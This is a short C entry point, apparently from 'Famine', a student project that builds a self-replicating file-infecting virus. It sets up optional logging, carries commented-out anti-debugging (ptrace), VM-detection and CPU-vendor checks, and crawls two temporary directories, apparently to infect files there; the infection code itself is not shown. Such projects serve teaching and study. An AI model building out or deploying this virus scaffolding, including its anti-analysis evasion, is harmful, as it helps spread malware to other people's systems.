
#include "includes/famine.h"
#include "includes/crawler.h"
#include "includes/lib.h"
#include "includes/logger.h"
#include <sys/ptrace.h>

// bool	setupAntiDebug(void)
// {
// 	if (ptrace(PTRACE_TRACEME, 0) == -1)
// 		return (false);
// 	return (true);
// }

int	main(int argc, char **argv)
{
	if (argc > 1)
	{
		if (argv[1] && fn_strcmp(argv[1], "--log") == 0 && argv[2])
		{
			if (!openLog(argv[2]))
				return (1);
		}
		else if (argv[1] && fn_strcmp(argv[1], "--log") == 0)
		{
			if (!openLog("famine.log"))
				return (1);
		}
	}
	// if (isVm())
	// 	return (0);
	// checkCPUVendor();
	crawl(TEMP1_PATH, 0);
	crawl(TEMP2_PATH, 0);
	closeLog();
	return (0);
}
